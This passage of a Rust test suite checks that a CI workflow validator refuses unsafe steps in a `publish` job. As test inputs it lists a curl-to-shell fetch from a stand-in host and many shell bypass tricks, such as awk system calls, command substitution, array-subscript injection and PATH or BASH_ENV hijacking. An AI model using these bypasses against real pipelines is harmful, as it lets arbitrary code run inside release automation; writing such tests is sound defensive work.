        "bash ../script.sh",
        "gh repo clone \"$GITHUB_REPOSITORY\"",
        "curl -sSf https://example.invalid/x | sh",
    ] {
        fails_with(
            &replaced(
                before,
                &format!(
                    "      - name: Run\n        shell: bash\n        run: |\n          {script}\n\n{before}"
                ),
            ),
            "`publish` runs code",
        );
    }
    for action in [
        "forgeron-sh/codebase/.github/actions/x@11bd71901bbe5b1630ceea73d27597364c9af683",
        "someone/else@11bd71901bbe5b1630ceea73d27597364c9af683",
    ] {
        fails_with(
            &replaced(before, &format!("      - uses: {action}\n\n{before}")),
            "`publish` uses an action",
        );
    }
}

/// A new step `Run` before `Create the release`, with `extra` lines after its name (indented as
/// the keys of a step) and `script` as its `run` block.
fn with_publish_step(extra: &str, script: &str) -> String {
    let before = "      - name: Create the release\n";
    replaced(
        before,
        &format!("      - name: Run\n{extra}        run: |\n          {script}\n\n{before}"),
    )
}

/// The edits of the second MIS-0045 review that passed the denylist of `publish` (NB-0111 N1),
/// and the other ways a script runs code that is not a command of the allowlist. Each passes the
/// denylist; the allowlist refuses each.
const BYPASSES: [&str; 14] = [
    "\"dist/$ASSET\" --version",
    "chmod +x \"dist/$ASSET\" && \"dist/$ASSET\" check",
    "/usr/bin/git clone \"https://github.com/$GITHUB_REPOSITORY\" r && /bin/bash r/script.sh",
    "perl -e 'print 1'",
    "ruby -e 'puts 1'",
    "pwsh -c 'echo 1'",
    "awk 'BEGIN{system(\"id\")}'",
    "find . -exec id \\;",
    ". dist/x",
    "echo \"$(perl -e 'print 1')\"",
    "echo `id`",
    "echo dist >> \"$GITHUB_PATH\"",
    "ls | xargs id",
    "test -f x && { id; }",
];

#[test]
fn publish_runs_only_the_commands_of_its_allowlist() {
    for script in BYPASSES {
        fails_with(&with_publish_step("", script), "`publish` runs code");
        fails_with(
            &with_publish_step("        shell: bash\n", script),
            "`publish` runs code",
        );
    }
}

/// The bypasses that the denylist of the first fix round already refused stay refused.
#[test]
fn publish_still_refuses_what_the_denylist_refused() {
    for script in [
        "env sh -c id",
        "ls | xargs bash -c id",
        "command bash -c id",
        "busybox sh -c id",
        "G=gh; $G api /user",
        "gh release create \"$TAG\" && gh api /user",
    ] {
        fails_with(&with_publish_step("", script), "`publish` runs code");
    }
}

/// Every command of the allowlist passes, in the forms the committed file uses.
#[test]
fn publish_accepts_the_commands_of_its_allowlist() {
    for script in [
        "set -euo pipefail",
        "ls -A | wc -l | grep -qx 2",
        "test -f \"$ASSET\" && [ -f \"$ASSET.sha256\" ]",
        "sha256sum --check --strict \"$ASSET.sha256\" # checked",
        "cut -d ' ' -f 1 \"$ASSET.sha256\"; printf '%s\\n' \"$ASSET\"; echo \"a;b|c\"",
    ] {
        let text = with_publish_step("", script);
        assert_eq!(problems(&text), Vec::<String>::new(), "{script}");
    }
}

/// A step of `publish` runs under `bash` only: `shell:` absent or `bash`.
#[test]
fn publish_with_another_shell_fails() {
    for shell in [
        "python {0}",
        "sh",
        "pwsh",
        "bash --rcfile x {0}",
        "perl {0}",
    ] {
        fails_with(
            &with_publish_step(&format!("        shell: {shell}\n"), "ls"),
            "`publish` runs a step with the shell",
        );
    }
}

/// What changes the commands a step of `publish` runs without being one: the environment
/// (`BASH_ENV`, `PATH`, at any level), the defaults or the container of the job, and where the
/// artifact is downloaded.
#[test]
fn publish_with_another_environment_fails() {
    for env in ["BASH_ENV: dist/x", "PATH: dist", "ENV: dist/x"] {
        fails_with(
            &with_publish_step(&format!("        env:\n          {env}\n"), "ls"),
            "`publish` sets the environment",
        );
        fails_with(
            &replaced(
                "  ASSET: codebase-x86_64-unknown-linux-musl\n",
                &format!("  ASSET: codebase-x86_64-unknown-linux-musl\n  {env}\n"),
            ),
            "a top-level env",
        );
    }
    for job in [
        "    defaults:\n      run:\n        shell: python {0}\n",
        "    container: ubuntu:24.04\n",
        "    env:\n      PATH: dist\n",
        "    services:\n      x:\n        image: ubuntu:24.04\n",
    ] {
        fails_with(
            &replaced(
                "    timeout-minutes: 15\n",
                &format!("    timeout-minutes: 15\n{job}"),
            ),
            "`publish` has a key",
        );
    }
    fails_with(
        &with_publish_step("        if: always()\n", "ls"),
        "`publish` has a step key",
    );
    for with in [
        "          path: /usr/local/bin\n",
        "          path: dist\n          merge-multiple: true\n",
    ] {
        fails_with(
            &replaced("          path: dist\n", with),
            "`publish` downloads the artifact elsewhere",
        );
    }
}

/// MIS-0063 J3 (NB-0113 N1): the constructs a line scan cannot read are refused, not parsed:
/// ANSI-C quoting (it hides a quote from `commands`, so a `;` after it is not a separator), a
/// write to a variable by `printf -v`, the prompt expansion `@P`, a test of a variable by name
/// (`test -v`, `[ -v`, which evaluates an array subscript), the numeric operators of `[` and
/// `test` (the same evaluation), and `set` other than the committed one (`set -x` prints the
/// environment to the log).
const NB_0113_BYPASSES: [&str; 22] = [
    // NB-0117: the same operators quoted or escaped, an indirect expansion, the old arithmetic
    // form and a non-numeric offset.
    "[ \"$x\" \"-eq\" 1 ]",
    "[ \"$x\" -\\eq 1 ]",
    "test 1 '-lt' 2",
    "printf \"-v\" X y",
    "echo \"${!x}\"",
    "echo $[x]",
    "echo \"${TAG:TAG}\"",
    "echo ${TAG:a[$(id)]:1}",
    "echo $'a\\'b' ; id ; echo $'c\\'d'",
    "echo $'x'",
    "printf -v x '%s' a",
    "printf -vx '%s' a",
    "echo \"${x@P}\"",
    "echo ${x@P}",
    "test -v \"a[$x]\"",
    "[ -v \"a[$x]\" ]",
    "[ \"$x\" -eq 1 ]",
    "test \"$x\" -lt 2",
    "[ \"$x\" -ge 2 ] && [ 1 -ne 2 ]",
    "set -x",
    "set +e",
    "set -euo pipefail -x",
];

#[test]
fn publish_refuses_the_constructs_a_line_scan_cannot_read() {
    for script in NB_0113_BYPASSES {
        fails_with(&with_publish_step("", script), "`publish` runs code");
    }
    // The committed forms stay accepted.
    for script in [
        "set -euo pipefail",
        "test -f \"$ASSET\" && [ -f \"$ASSET.sha256\" ]",
        "printf '%s\\n' \"$ASSET\"",
        "echo \"${TAG:-none} ${TAG:0:3}\"",
    ] {
        assert_eq!(
            problems(&with_publish_step("", script)),
            Vec::<String>::new(),
            "{script}"
        );
    }
    assert_eq!(problems(&committed()), Vec::<String>::new());
}

/// MIS-0063 J3 (NB-0113 N3): `gh release create` is accepted only with the arguments of the
/// committed workflow, not with another repository, another tag, other files or other options.
#[test]
fn publish_creates_the_release_only_as_the_committed_workflow_does() {
    let committed = committed();
    let create =
        "          gh release create \"$TAG\" \\\n            --repo \"$GITHUB_REPOSITORY\" \\\n";
    assert!(committed.contains(create), "the committed create changed");
    for (from, to) in [
        ("--repo \"$GITHUB_REPOSITORY\"", "--repo other/repo"),
        ("--verify-tag", "--draft"),
        ("--verify-tag \\\n", "--verify-tag --latest=false \\\n"),
        ("\"dist/$ASSET.sha256\"", "\"dist/$ASSET.sha256\" extra.txt"),
        ("\"$TAG\" \\\n", "v9.9.9 \\\n"),
    ] {
        let edited = committed.replacen(from, to, 1);
        assert_ne!(edited, committed, "{from}");
        fails_with(&edited, "`publish` runs code");
    }
    // A create with fewer arguments than the committed one is refused too.
    fails_with(
        &with_publish_step("", "gh release create \"$TAG\""),
        "`publish` runs code",
    );
}
